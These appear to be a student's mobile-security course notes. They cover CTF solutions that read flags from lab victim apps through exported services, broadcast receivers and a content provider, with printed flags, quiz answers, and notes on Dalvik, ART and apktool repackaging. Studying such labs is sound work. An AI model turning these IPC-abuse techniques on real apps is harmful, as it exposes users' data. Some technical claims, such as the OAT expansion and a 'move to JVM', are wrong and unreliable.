i.setAction("com.mobiotsec.intent.action.LOCATION_ANNOUNCEMENT");
i.putExtra("location", currLoc);
sendBroadcast(i);
```

Solution

First thing first, we need as said to declare an intent filter with the required intent to get the location, which will be called from inside the victim app via the startForegroundService() method:

\<service android:name=".LocationService" android:exported="true"\> \<intent-filter\> \<action android:name="com.mobiotsec.intent.action.GIMMELOCATION" /\> \<category android:name="android.intent.category.LAUNCHER" /\> \</intent-filter\> \</service\>

Then, we need to declare 2 location permissions, to correctly retrieve the location via Service call (also, others can be FOREGROUND\_SERVICE and INTERNET to further get access to location and sending of data via internet data).

In our location service, we need to start the Service call inside the onCreate method and then retrieve via a Broadcast Receiver the correct location. One approach, which I followed, is based on the newer API based on:

fusedLocationClient = LocationServices.*getFusedLocationProviderClient*(this);

We have also to define the onStartCommand call, which handles incoming commands or start requests from clients. This way, we get data from services and get the corresponding callback data from intents when they’re called. This makes us start the location retrieval logic, also spawning a corresponding notification if needed. In any case, the service will be recreated in case it’s killed via this method return variable.

As said, one can define a particular getCurrentLocation*()* method to properly get data and correctly retrieve latitude, longitude and altitude (if you open the Python checker script, this is what gets called; the teacher also told us about the script for this challenge must be called in order to see the flag).

Here, we see if the correct permission was granted, then we create a callback to receive the broadcast location data via the correct intent, and then simply retrieve everything:

package com.example.whereareyou; import android.Manifest; import android.app.Notification; import android.app.NotificationChannel; import android.app.NotificationManager; import android.app.Service; import android.content.Context; import android.content.Intent; import android.content.pm.PackageManager; import android.location.Location; import android.os.IBinder; import android.os.Looper; import android.util.Log; import androidx.annotation.Nullable; import androidx.core.app.NotificationCompat; import androidx.core.content.ContextCompat; import com.google.android.gms.location.FusedLocationProviderClient; import com.google.android.gms.location.LocationCallback; import com.google.android.gms.location.LocationRequest; import com.google.android.gms.location.LocationResult; import com.google.android.gms.location.LocationServices;

```
public class LocationService extends Service {
    private static final String TAG = "MOBIOTSEC";
    private FusedLocationProviderClient fusedLocationClient;
```

@Override

```
    public void onCreate() {
        super.onCreate();
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this);
        startForegroundServiceNotification(); // Start foreground service with a notification
    }
```

@Nullable @Override

```
    public IBinder onBind(Intent intent) {
        return null;
    }
```

@Override

```
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && "com.mobiotsec.intent.action.GIMMELOCATION".equals(intent.getAction())) {
            startLocationUpdates(); // Start location updates when the appropriate intent is received
        }
        return START_STICKY;
    }
    private void startForegroundServiceNotification() {
        String channelId = "location_service_notification";
```

NotificationCompat.Builder notificationBuilder = new NotificationCompat.Builder(this, channelId) .setSmallIcon(android.R.drawable.*ic\_dialog\_info*) .setContentTitle("Location service") .setPriority(NotificationCompat.*PRIORITY\_DEFAULT*);

```
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
```

NotificationChannel channel = new NotificationChannel(channelId, "Location Service Notification", NotificationManager.*IMPORTANCE\_DEFAULT*);

NotificationManager notificationManager = getSystemService(NotificationManager.class); notificationManager.createNotificationChannel(channel);

```
        }
        Notification notification = notificationBuilder.build();
        startForeground(1, notification);
    }
    private void startLocationUpdates() {
        if (checkLocationPermission()) {
            // Define the location request
            LocationRequest locationRequest = new LocationRequest();
            locationRequest.setPriority(LocationRequest.PRIORITY_HIGH_ACCURACY);
            locationRequest.setInterval(1000);
            // Create the location callback
            LocationCallback locationCallback = new LocationCallback() {
```

@Override

```
                public void onLocationResult(LocationResult locationResult) {
                    super.onLocationResult(locationResult);
                    for (Location location : locationResult.getLocations()) {
                        // Handle the received location
                        sendLocationBroadcast(location);
                    }
                }
            };
```

fusedLocationClient.requestLocationUpdates(locationRequest, locationCallback,

Looper.*getMainLooper*());

```
        } else {
            Log.e(TAG, "Location permission not granted");
        }
    }
    private boolean checkLocationPermission() {
        return ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) ==
```

PackageManager.*PERMISSION\_GRANTED*;

```
    }
    private void sendLocationBroadcast(Location location) {
        Intent i = new Intent("com.mobiotsec.intent.action.LOCATION_ANNOUNCEMENT");
        i.putExtra("location", location);
        sendBroadcast(i);
        Log.i(TAG, "Sent location broadcast");
    }
}
```

The MainActivity in this case can be created with simply the onCreate method, but we can explicitly call the LocationService class just defined as follows:

package com.example.whereareyou; import android.content.Context; import android.content.Intent; import android.os.Bundle; import androidx.appcompat.app.AppCompatActivity;

```
public class MainActivity extends AppCompatActivity {
```

@Override

```
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Context context = getApplicationContext();
        Intent explicitIntent = new Intent(context, LocationService.class);
        context.startService(explicitIntent);
    }
}
```

If everything goes well, inside the prompt for *adb logcat* command, you can see:

```
10-29 18:38:13.234 20208 20208 I MOBIOTSEC: Good job! The flag is
FLAG{piger_ipse_sibi_obstat}
10-29 18:38:14.232   620   636 W AlarmManager: Unrecognized alarm
listener
com.android.server.location.gnss.GnssLocationProvider$$ExternalSyntheticL
ambda10@90b1290
10-29 18:38:14.236 20208 20208 I MOBIOTSEC: Good job! The flag is
FLAG{piger_ipse_sibi_obstat}
```

IF THE CHALLENGE DOES NOT SEEM TO WORK OR PRINT THE FLAG

It’s actually a normal condition particular to this challenge. It seems related to the fact that the service immediately gets killed if it’s not launched as a foreground service, this way requiring also a notification launched as you can see here with the LocationFusedClient API that you saw above.

There’s no universal way to solve (as of now) – so, in case just give up (after some days of trying I managed to make it work, be resilient, but daunted).

#### 7.2 QUESTIONNAIRE 4 – LECTURE 5

1) Activities: a. can run automatically b. are the only way for a user to interact with an app c. can perform long-running operations

Inside activities, there are graphical threads which make one “freeze” if it takes too much time. In those, we don’t consider “heavy” operations (per-say, long operations are made by services, which can be executed in background, while activities are on foreground).

All Android components can’t be executed by themselves (via a user event, the user interacting with the app or the system).

2) Activities transitions between states are: a. triggered by the user b. triggered by the user and by events sent by the OS c. triggered by events sent by the OS

The Activity is the only component interacting with the user and decides how to code the intervention and decides how to make it understandable to the app.

3) Services: a. should be started through explicit intents b. should be started through both explicit and implicit intents c. should be started through implicit intents

This is both for security purposes and to specify which components to call.

4) A bound service keeps running: a. until it completes its action b. until one of the calling component is running c. until the Android OS decides so

A bound component is a client-server binding, so one forgets it’s actually “bound to the component”, via the called and the calling service

5) If a calling component wants to communicate with a service, it should rely on:

a. messengers or AIDL b. intents c. broadcast events

The first one starts communications for components, broadcast are “one-shot/one-kill”, intents are just to “start communication, receive response”. It’s more common to have services sending between each other a lot of data, not activities.

6) Broadcast receivers: a. intercept explicit intents b. intercept any system wide events c. intercept specific system wide events

There is the mapping for the service calling via intent filter; we can declare them real-time, but the receiver will map “the specific” event via manifest.

7) A content provider authority can handle: a. a single table b. multiple tables of the same content provider c. multiple tables of different content providers

A content provider makes us access database tables, so we can access multiple tables for the same content provider (mapped via URI) (also, the content provider authority is just a string).

8) Content Providers: a. might depend from the underlying structure of the data source according to the developer b. do not depend from the underlying structure of the data source c. depend from the underlying structure of the data source

The content provider gives a URI as a result to access tables, then the content resolver will be dependent on data and its types.

### 8 COMPILATION PROCESS – DALVIK, ART AND FILES (LECTURE 6)

As you can see from figure, the compilation process involves the usage of a standard Java compiler that treats it as bytecode.

- Every single class file is compressed as .jar format, then executed from the Java Virtual Machine (JVM)
- We moved from Dalvik Virtual Machine (DVM) (which was used up to Android KitKat 4.4) to JVM because of execution in the virtual machine and allow execution on any mobile device, without considering the underlying architecture

The DVM is optimized to run on simple and limited devices and its structure; we might consider moving from JVM to DVM only if we want to achieve performance (especially high-performance).

![Image on page 55, not described yet](images/9a24615f9421.webp)

In the case of .c,.cpp,.h files, we depend on the underlying architecture, because the code will be converted to machine code in the .so format.

In understanding why we moved from Dalvik to ART (Android Runtime), we need to understand a bit more precisely what is happening: resources and native code are zipped in the .apk format. The source code is then compiled in .dex file.

The .apk file will then be handled and installed by the Android OS itself. To perform and execute in an optimized way the translation from .dex files split then into Java bytecode, we have two different situations, according to the environment (figure taken from here):

![Image on page 55, not described yet](images/abc86e0c9413.webp)

The left one is the legacy one (Dalvik up to 4.4), while the right one is what is used nowadays (ART).

1. *Dexopt* (DEX Optimizer) – Used before *AOT* came to Android and was used to optimize *DEX*

- This is a tool used in Android's ART to optimize the execution of Android apps. It works on Android's Dalvik bytecode (*.*dex files), which are transformed from Java bytecode.
- One of the key tasks of *dexopt* is to perform optimizations on the *.*dex files to make them more efficient for execution.
- It replaces certain instructions with optimized versions to improve performance - For example, it can replace virtual invoke instructions with optimized versions that include the *vtable* index of the method being called
- This reduces the need for method lookup during execution, making the code run faster
- The result is an odex (optimized Dex) file, which is like the original one but contains optimized instructions. The odex file is then used by the ART for more efficient execution.
- More on odex files here, to get a good idea

2. *Dex2oat* (DEX to OAT Compiler) – Used to compile *DEX* into *OAT* which may contain *ELF*

- This is another tool in Android's ART that plays a crucial role in performance improvement. It is responsible for converting the *.*dex files into a different format called *.*oat (*Optimized* *Abstract Syntax Tree*).
- An *.*oat file is essentially an *.*elf (Executable and Linkable Format) file, which contains both *dex* and native code.
- Unlike *.*dex files, which are bytecode interpreted by the DVM, *.*oat files contain code that can be executed natively by the processor
- This conversion from Dex to OAT is known as Ahead-of-Time (AOT) compilation, which is done during the app's installation on the device.
- Instead of interpreting bytecode on the fly (Just-in-Time/JIT compilation used by Dalvik), ART compiles most of the app's code ahead of time, resulting in better performance.

While running applications within a virtual machine (VM) does provide a degree of isolation and security through a sandbox model, it's important to recognize that the sandbox alone doesn't make everything inherently secure. Infact, isolation guarantees attacks can be redirected precisely on a particular thing, controlling and allocating resources carefully.

The right figure displays an example of Dalvik bytecode.

This Dalvik bytecode represents a method that

![Image on page 56, not described yet](images/f0162887ce27.webp)

takes an integer and an object of the Peppa class, invokes the pig method on the Peppa object, adds the result to the original integer, and returns the sum as an integer.

The method essentially decorates or augments the input integer with the result of the pig method.

A few key points on Dalvik:

- Dalvik knows about OO concepts
- Classes, methods, fields, "object instances"
- Dest-to-src syntax

```
•  E.g., "move r3, r2" means r2 → r3
```

- It supports many types

```
•  Built-in: V (void), B (byte), S (short), C (char), I (int), Z
   (boolean), ...
```

- Actual Classes (syntax: L\<fullyqualifiedclassname\>;)

```
▪  Landroid.content.Intent;
▪  Lcom.mobiotsec.Peppa;
```

The following figures represent an example of a class and Dalvik bytecode associated with the method pig:

![Image on page 57, not described yet](images/e02a00286b72.webp)

![Image on page 57, not described yet](images/05a8ff7542e1.webp)

So, the Dalvik bytecode method pig(I)I is essentially the compiled version of the pig method in the Java code, and both perform the same operation: doubling the value of the input integer x.

Following, the bytecode for the foo method:

![Image on page 57, not described yet](images/37ebeaa710e5.webp)

Other examples of Dalvik instructions (documentation here):

- Moving constants/immediates/registers into registers

```
•  const v5, 0x123
•  move v4, v5
```

- Math-related operations (many, many variants)

```
•  add-int v1, v3, v0
•  mul-int/lit8 v0, v2, 0x2
```

- Method invocation

```
•  invoke-virtual {v4, v3}, Lcom/mobisec/Peppa;->pig(I)I
•  invoke-static ...
•  invoke-{direct, super, interface} ...
```

- Getting return value

```
•  invoke-virtual {v4, v3}, Lcom/mobisec/Peppa;->pig(I)I
•  move-result v5
```

- Set/get values from fields

```
•  iget, iget-object, ...
•  iput, iput-object, ...
```

- sget, sput ... (for static fields)
- Instantiate new object

```
•  new-instance v2, Lcom/mobisec/Peppa;
```

- Conditionals / control flow redirection

```
•  if-ne v0, v1, :label_a
... :label_a
•  goto :label_b
```

Which component is actually executing Dalvik?

- In the past, up to Android 4.4, the component responsible for executing Dalvik bytecode was the DVM, which used the shared library libdvm.so
- DVM used a JIT compilation involves compiling code from Dalvik bytecode into machine code just before it's about to be execute (when about to execute a method, compile it and run) - Compile process: "Dalvik bytecode → machine code"
- Rephrasing: "compilation on demand"
- This means DVM didn't compile the entire application ahead of time
- As part of the JIT compilation process, the compiled machine code was stored in a cache.
- This cache contained the compiled code for methods that had already been executed

The old DVM was replaced by the ART (Android Run-Time). Other features:

- This was optional in Android 4.4, mandatory in Android 5
- It compiles the bytecode during the installation process itself
- Ahead-Of-Time (AOT) compilation
- Compilation happens at app installation time

We can list some pros and cons by ART against DVM:

- Pros:
- The app boot and execution are *much* faster

![Image on page 58, not described yet](images/392617e1781a.webp)

- Because everything is already compiled
- Cons:
- ART takes more space on RAM & disk
- Installation time takes *much* longer
- Bad repercussion on system upgrades, should take circa 15 minutes
- App optimization of older Android versions are infact caused by ART
- like the right figure, present in older Android versions (I do remember it)

An updated version of ART was introduced in Android 7 (Nougat) based on:

- Profiled-guided JIT/AOT
- This is a technique that uses profiling data to improve the performance of compiled code which can be used both for JIT/AOT
- This basically improves performance, reduces app size and fastens app startup - ART profiles and app and precompiles the "hot" methods, which are the ones most likely to be executed during app runtime
- Other parts of the app that are deemed less critical or less frequently used are left uncompiled - One of the intelligent aspects of this approach is that it doesn't just precompile the most frequently used methods; it also considers methods that are "near to be used”. The *startActivity* method is one that usually is already compiled because it’s very frequently used.
- To avoid impacting the device's performance during regular usage, precompilation is scheduled to occur when the device is idle and charging
- One of the most significant advantages of this approach is the rapid path to app installation or upgrade. By precompiling the most critical parts of the app in an intelligent manner, users experience faster app loading times and responsiveness right from the start

Here you can find a comparison table – basically, the latest introduced gives a tradeoff between the other two, which have their own pros and cons (some more precise slides on “Dalvik and ART” here):

![Image on page 59, not described yet](images/d8ba9468e6f1.webp)

ODEX (Optimized DEX) files are created thanks to dexopt (.dex → dexopt → .odex)

- It is optimized DEX, so it improves the boot time and overall runtime performance of apps
- They basically precompile parts of the app’s bytecode into optimized machine code - Most system apps that start at boot are ODEXed
- Note: ODEX is an additional file, next to an APK

They also have cons:

- ODEX files consume additional storage space on the device, as they are essentially duplicates of the original Dalvik bytecode
- They are device-dependent because they contain native machine code (still bytecode)

The analogous of ODEX for ART is tricky - the ART uses two formats:

- ART format (.art files)
- It contains pre-initialized classes and objects
- It's used to store pre-initialized versions of the classes and objects used by the app.
- OAT files (*O*f *A*head *T*ime)
- These are created during the AOT compilation process in ART
- OAT files are cached on the device to speed up app loading times
- They are used to store compiled bytecode that has been converted into machine code, wrapped in an ELF file
- Usually, they contain one or more DEX files (the actual Dalvik bytecode)
- They are obtained via *dex2oat* tool (usually run at install time)

The confusing part is this: .odex files no longer represent "Optimized DEX" as they did in the DVM - You still have .odex files but in ART, they are essentially OAT-formatted files

- On the other hand, .oat files are also used in ART and contain compiled bytecode wrapped in an ELF using the tool explained before

Basically, they serve the same purpose in optimizing app execution. Let’s answer another question: when are these two formats used?

- ART format:
- It’s represented only by the boot.art file, which contains pre-initialized memory for most of the Android framework.
- It plays a significant role in improving the boot time, because it minimizes the need to perform expensive initialization operations at runtime, resulting in faster boot - OAT format:
- The format is used to store pre-compiled, machine code versions of Android framework
- The primary file of interest is typically boot.oat
- It has the pre-compiled versions of the most important Android framework libraries
- All the "traditional" ODEX files are OAT files
- To inspect OAT files, Android provides a tool called oatdump

When a new app is starting, all apps processes are created by forking Zygote (ideas on this here and here).

- This process serves as a template for creating new app processes
- It's conceptually similar to the init process in the Android system, responsible for initializing and managing various system-level processes
- One key optimization trick is that the boot.oat file, which contains pre-compiled Android framework libraries, is already mapped in memory
- This means that there's no need to reload the entire Android framework when starting a new app
- If you kill the Zygote process, nothing will be executed anymore

Now, action time: as said before, the .apk files are essentially .zip files. Specifically, they contain:

- AndroidManifest.xml (compressed)
- classes.dex (raw Dalvik bytecode)
- resources.arsc (compressed)
- res/\*.xml (compressed)
- Also: native libraries, configuration files, signing information, licensing information

We can simply unzip the whole thing via: \$ unzip app.apk. With the command you will find:

- AndroidManifest.xml (compressed)

```
-  classes.dex
```

- resources.arsc (compressed)

Finding an .apk is easy; it’s only a matter or where to take them/your site of choice. In the lecture, it’s shown an example of the Discord *.*apk file, which has this content when unzipped:

![Image on page 61, not described yet](images/ec9ec4aa9678.webp)

The code itself it’s inside the *.*dex files, but we might come across a shared lib folder, which contains the files and shared libraries in order to make the app work on said device:

![Image on page 61, not described yet](images/8b3c2579192f.webp)

For Java/Kotlin, everything is independent from the underlying architecture.

Another important directory is the META.INF one, which contains all the signature information within the app itself. Here you will find some RSA files with hold the signature files (.SF):

![Image on page 61, not described yet](images/9e1d90b4e0db.webp)

There is also a MANIFEST.MF file, which as an hash associated to files to ensure integrity of each original file. Below, there is a simple screen of part of its content:

![Image on page 62, not described yet](images/b5a921eb02cc.webp)

Introducing the process of disassembling: we take a look at the source code of the application itself. More technically:

- it’s the process of moving from *decompressed bytecode* to a more *human-readable bytecode* - a conversion back to the original programming language is not possible; instead, machine code can be converted to assembly (so, it is machine-independent)
- the process is always successful (1-to-1 mapping from uncompressed/compressed data)

Decompiling is different:

- we move *from a compressed bytecode* *to the original Java source code*
- easier to analyze the logic and enables devs to modify/extend app functionalities/logic - the process is much harder and eventually we end up with some errors and issues
- caused for example from code obfuscation/too much complex inner logic

There are several tools that allow you to disassemble an application. In our case we analyze *apktool*, which allows us to get to the uncompressed Dalvik bytecode.

![Image on page 62, not described yet](images/83a264b5fafb.webp)

Here you will see a term called *baksmaling*, which is specifically designed to disassemble Dalvik bytecode (DEX files) into a more human-readable format, such as Smali code. Good idea of baksmali here.

Let’s clarify both these unfamiliar terms:

- "Smali" is a human-readable representation of Dalvik bytecode, like

![Image on page 62, not described yet](images/822f1f9f71ed.webp)

assembly language. It is used to understand the structure and logic of

Android apps at a low level.

- "Baksmali" is the reverse process of converting Dalvik bytecode (in

DEX files) back into Smali code. Essentially, baksmali is a disassembler for Dalvik bytecode.

Documentation for both commands is here and here; briefly, we can explain the following ones:

```
-  $ baksmali disassemble app.apk -o app
```

- Disassemble DEX files
- Output: a .smali file for each class
- Dalvik bytecode in "smali" format

```
-  $ smali assemble app -o classes.dex
```

- Assembler for DEX files *apktool* basically embeds both formats (baksmali/smali), it packs/unpacks APKs, including resources and manifest files. Some common usages might be the following ones:

```
-  $ apktool d app.apk -o output
-  $ apktool b output -o patched.apk
```

- Used for repackaging attacks

If we look inside the smali folder of an app which went under the treatment of apktool command, we can get something like this (human-readable and pretty much understandable):

![Image on page 63, not described yet](images/81b17b71f22b.webp)

The classes themselves have not so human-readable names, at least looking at their folders, but luckily their content is.

![Image on page 63, not described yet](images/bd0ce433c4ea.webp)

To edit/modify code of an application, a good process is disassembling the application, modifying the *.smali* files and then reassembling/recompiling everything from scratch. This process is always successful.

Instead, if you want to understand the code of an application, the decompiling process is much more useful, because you can see the original Java code that has been reconstructed.

Again, disassembly vs decompilation is as follows:

- Disassembly
- classes.dex binary file → Dalvik bytecode "smali" representation
- machine code bytes → assembly representation (mov eax, edx)
- Decompilation
- Go from assembly/bytecode to source code-level representation
- Dalvik bytecode → Java source code

Some tools to decompile:

- All-in-one tools
- JEB (commercial product, free version available here)
- *BytecodeViewer* (here)
- jadx (the one used in the course)
- Using a Java decompiler (Java bytecode → Java)
- Dalvik bytecode → Java bytecode (dex2jar – here)
- Java bytecode → Java source code (jd-GUI – here)

In the decompilation phase:

- Decompiling Dalvik bytecode is usually simple
- Packing techniques and obfuscation tricks try to make decompilers' lives difficult - When they don't work, you gotta read the bytecode

#### 8.1 CHALLENGE 5 – JUSTLISTEN

Challenge description:

*The flag is announced on the system with a broadcast intent with action victim.app.FLAG\_ANNOUNCEMENT* Solution

This challenge is quite easier; we simply have to declare a receiver like this inside manifest file:

*\<receiver android:name=".MyBroadcastReceiver" android:exported="false"\>* *\<intent-filter\>* *\<action android:name="victim.app.FLAG\_ANNOUNCEMENT" /\>* *\</intent-filter\>* *\</receiver\>*

We then create a class, say MyBroadcastReceiver extending BroadcastReceiver, which calls the intent action specified in the challenge text.

As always our biggest enemy won’t be the challenge, but APIs and compatibility; I managed to make it work simply retrieving the intent extras and getting the flag as follows:

*package com.example.justlisten* *import android.content.BroadcastReceiver* *import android.content.Context* *import android.content.Intent* *import android.util.Log*

```
class MyBroadcastReceiver : BroadcastReceiver() {
```

*private val TAG = "MOBIOTSEC"*

```
    override fun onReceive(context: Context?, intent: Intent?) {
        //Simply check whether the intent gets called via the correct broadcast call
```

*val intent\_action = intent!!.action*

```
        if (intent_action == "victim.app.FLAG_ANNOUNCEMENT") {
            // Get data from extras and possibly flag
```

*val bundle = intent!!.extras* *val flag = bundle!!.getString("flag")*

*Log.i(TAG, flag!!)*

The main activity simply calls the class and receives intent:

*package com.example.justlisten* *import android.content.BroadcastReceiver* *import android.content.IntentFilter* *import android.os.Bundle* *import androidx.activity.ComponentActivity*

```
class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
```

*super.onCreate(savedInstanceState)*

```
        //Simply call the register receiver class
```

*val br: BroadcastReceiver = MyBroadcastReceiver()* *this.registerReceiver(br, IntentFilter("victim.app.FLAG\_ANNOUNCEMENT"))*

So the prompt will be like this:

```
--------- beginning of main
10-31 21:56:44.804 25060 25060 E MOBIOTSEC: victimapp:: onCreate
10-31 21:56:44.804 25060 25060 E MOBIOTSEC: victimapp:: setting the flag
10-31 21:56:44.805 25060 25060 E MOBIOTSEC: victimapp:: broadcasting the
flag
10-31 21:56:44.805 25019 25019 I MOBIOTSEC: FLAG{carpe_diem}
```

#### 8.2 CHALLENGE 6 – JOKEPROVIDER

Challenge description:

*This task will let you play with Content Providers.*

*The target app exposes a Content Provider. Find all jokes authored by "elosiouk" and concatenate them.* *That's the flag.*

*Some partial info on the target app:* *======================================================================* *\<?xml version="1.0" encoding="utf-8"?\>* *\<manifest xmlns:android="http://schemas.android.com/apk/res/android"* *package="com.example.victimapp"\>* *\<application* *android:allowBackup="true"* *android:icon="@mipmap/ic\_launcher"* *android:label="@string/app\_name"* *android:roundIcon="@mipmap/ic\_launcher\_round"* *android:supportsRtl="true"* *android:theme="@style/Theme.VictimApp"\>* *....* *\<provider* *android:name=".MyProvider"* *android:authorities="com.example.victimapp.MyProvider"* *android:enabled="true"* *android:exported="true"\>* *\</provider\>* *\</application\>* *\</manifest\>* *======================================================================*

*String CREATE\_TABLE =* *" CREATE TABLE joke" +* *" (id INTEGER PRIMARY KEY AUTOINCREMENT, " +* *" author TEXT NOT NULL, " +*

```
                            " joke TEXT NOT NULL);";
```

*======================================================================* *static final String PROVIDER\_NAME = "com.example.victimapp.MyProvider";*

```
static final String TABLE_NAME = "joke";
static final String URL = "content://" + PROVIDER_NAME + "/" + TABLE_NAME;
static final int uriCode = 1;
static final UriMatcher uriMatcher;
    static{
        uriMatcher = new UriMatcher(UriMatcher.NO_MATCH);
        uriMatcher.addURI(PROVIDER_NAME, TABLE_NAME, uriCode);
```

*Useful documentation for solving this challenge:* *-) Content providers: https://developer.android.com/guide/topics/providers/content-provider-basics* *-) Package visibility: https://developer.android.com/training/package-visibility/declaring\#provider-authority* Solution

The challenge text basically tells anything we need to know: call a content provider which will give a list of jokes, inside of those there will be the flag.

Starting from the slides, the logic of retrieving via a cursor data from the ContentResolver revolves around giving the right URI to parse, composed of a list of jokes only if author matches.

Actually, the “joke” part is made by retrieving the right columns inside table, as follows. package com.example.jokeprovider import android.net.Uri import android.os.Bundle import android.util.Log import androidx.activity.ComponentActivity import java.lang.StringBuilder

```
class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
```

super.onCreate(savedInstanceState) val contentResolver = *contentResolver*

```
        // This is authorized inside the victim app, which is the right package to query
```

val contenturi = Uri.parse("content://com.example.victimapp.MyProvider/joke")

```
        // Define the tables and data (columns/rows) you want to retrieve (author and joke)
```

val projection = *arrayOf*("author", "joke")

```
        // Based on first code example here:
        // https://developer.android.com/guide/topics/providers/content-provider-basics?hl=it#kotlin
```

val cursor = contentResolver.query(contenturi, projection, null, null, null)

Having this projection over data, we retrieve data from cursor only if it exists and we leverage the projection on said “*author*” and “*joke*” columns, the converting into string the retrieved data. To do this, we might want to regex the data received, this way we will be able to get data no matter the flag format: package com.example.jokeprovider import android.net.Uri import android.os.Bundle import android.util.Log import androidx.activity.ComponentActivity import java.lang.StringBuilder

```
class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
```

super.onCreate(savedInstanceState)

```
        // This is authorized inside the victim app, which is the right package to query
```

val contenturi = Uri.parse("content://com.example.victimapp.MyProvider/joke")

```
        // Define the tables and data (columns/rows) you want to retrieve (author and joke)
```

val projection = *arrayOf*("author", "joke")

```
        // Specify the selection condition and arguments
```

val selection = "author = ?" val selectionArgs = *arrayOf*("elosiouk")

```
        // Based on first code example here:
        // https://developer.android.com/guide/topics/providers/content-provider-basics?hl=it#kotlin
```

val cursor = *contentResolver*.query(contenturi, projection, selection, selectionArgs, null) Log.i("MOBIOTSEC", "Cursor count: \${cursor?.*count*}")

```
        // Check the cursor count before iterating over it
        if (cursor != null && cursor.count > 0) {
            try {
                // Use a standard stringBuilder to do the thing
```

val flag = StringBuilder() val authorColumnIndex = cursor.getColumnIndex("author") val jokeColumnIndex = cursor.getColumnIndex("joke")

Log.i("MOBIOTSEC", "Retrieved cursor column index: '\$authorColumnIndex', '\$jokeColumnIndex'")

```
                while (cursor.moveToNext()) {
                    // Get all columns data
```

val author = cursor.getString(authorColumnIndex) val joke = cursor.getString(jokeColumnIndex)

Log.i("MOBIOTSEC", "Author: '\$author', Joke: '\$joke'")

```
                    if (author.equals("elosiouk")) {
```

flag.append(joke)

Log.i("MOBIOTSEC", "Flag composing with jokes: '\$flag'")

```
                    }
                }
                // Close the cursor when you are finished with it
```

cursor.close()

```
                // Extract the flag from the jokes
```

val extractedFlag = extractFlagFromJokes(flag.toString())

Log.i("MOBIOTSEC", "Flag extracted: '\$extractedFlag'")

```
            } catch (e: Exception) {
```

Log.e("MOBIOTSEC", "Error retrieving data from cursor: \${e.message}")

```
            }
        } else {
```

Log.e("MOBIOTSEC", "Error retrieving cursor data")

```
        }
    }
    private fun extractFlagFromJokes(jokes: String): String {
```

val regex = Regex("FLAG\\\\{(.+?)\\\\}") val matchResult = regex.find(jokes) return matchResult?.groupValues?.get(1) ?: "Flag not found"

You can see playing around a bit with terminal how you’re supposed to interact with the ContentResolver, like you can see here:

```
> adb shell content query --uri
content://com.example.victimapp.MyProvider/joke --projection
'author,joke'
Row: 0 author=0NoHtE, joke=mgSehB
Row: 1 author=2PUsKU, joke=1Mrj51
Row: 2 author=0NoHtE, joke=mgSehB
Row: 3 author=2PUsKU, joke=1Mrj51
…
```

![Image on page 69, not described yet](images/4912f6f8e2cd.webp)

Executing the code above, here is the flag retrieved:

```
--------- beginning of main
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Cursor count: 4
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Retrieved cursor column
index: '0', '1'
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Author: 'elosiouk', Joke:
'FLAG{Homo'
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Flag composing with jokes:
'FLAG{Homo'
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Author: 'elosiouk', Joke:
'_faber_'
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Flag composing with jokes:
'FLAG{Homo_faber_'
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Author: 'elosiouk', Joke:
'fortunae_'
11-04 22:01:50.542  4270  4270 I MOBIOTSEC: Flag composing with jokes:
'FLAG{Homo_faber_fortunae_'
11-04 22:01:50.543  4270  4270 I MOBIOTSEC: Author: 'elosiouk', Joke:
'suae}'
11-04 22:01:50.543  4270  4270 I MOBIOTSEC: Flag composing with jokes:
'FLAG{Homo_faber_fortunae_suae}'
```

Keep in mind that broadcast receiver is the only component which can get dynamically registered. If it’s already registered inside the Manifest, this is statically registered.

1) From which Android version was ART originally introduced?

a. 8.0 b. 6.0 c. 4.4

It was introduced in 4.4, so it became the standard soon after

2) Why did Google introduce DVM in Android?

a. Due to performance issues, because Android is a mobile OS, and it has more hardware restrictions than a desktop OS b. For security reasons, because the DVM can guarantee the isolation among apps c. For performance reasons because the execution of an app is faster when performed inside a DVM The third one is not formally wrong, but the first one it’s more correct, we must say.

3) A dex file contains:

a. the Dalvik bytecode obtained after the compilation of Java, Kotlin and C/C++ source code b. the Dalvik bytecode obtained after the compilation of Java and Kotlin source code c. the Dalvik bytecode obtained after the compilation of C/C++ source code

For C/C++ everything is compiled inside shared objects, while Java/Dalvik is bytecode for the machine.

4) Resources are:

a. zipped in the APK file in a compressed format b. compiled into the APK file c. zipped in the APK file in an uncompressed format

The resources are not compiled, inside the compressed resources there are Manifest/Classes/Resources files compressed.

5) What is the main difference between DVM and ART?

a. The compilation procedure of Dalvik bytecode into machine code b. The compilation procedure of Java source code into Dalvik bytecode c. The compilation procedure of Java source code into binary code

6) What is the main criterion used by the current Android versions to compile an app code AOT?

a. methods that are classified as "hot" ones are compiled AOT b. by default, all methods of the Android framework are compiled AOT c. by default, all methods of the developers' custom code are compiled AOT

The mirrored classes are created inside the Android compiler and creates something that can be used for the AOT mechanism.

7) Zygote is...

a. the name of the process in which a system service is executed b. the name of the process in which an app is executed c. the parent process of all the apps as the processes they execute in are forked from Zygote 8) What's the difference between the files boot.art and boot.oat?

a. boot.art contains pre-initialized classes and objects from the Android framework, while boot.oat contains pre-compiled classes from the Android framework b. boot.art contains pre-initialized classes and objects from the developers' custom code, while boot.oat contains pre-compiled classes from developers' custom code c. boot.oat contains pre-initialized classes and objects from the developers' custom code, while boot.art contains pre-compiled classes from developers' custom code

The part of the framework is inside the ART files, which happens just copy-pasting inside Android files, while developers’ code in the answer does not matter.

9) Disassembling means...

a. Obtaining the uncompressed Dalvik bytecode from the compressed one b. Obtaining the C/C++ source code from a shared object file c. Obtaining the Java source code from the Dalvik bytecode

The disassembling procedure revolves around conversion also for C/C++ files, but here we take the bytecode and make it in a format which is human-readable. Here there is a mapping between unconverted/converted code.

10) Decompiling means...

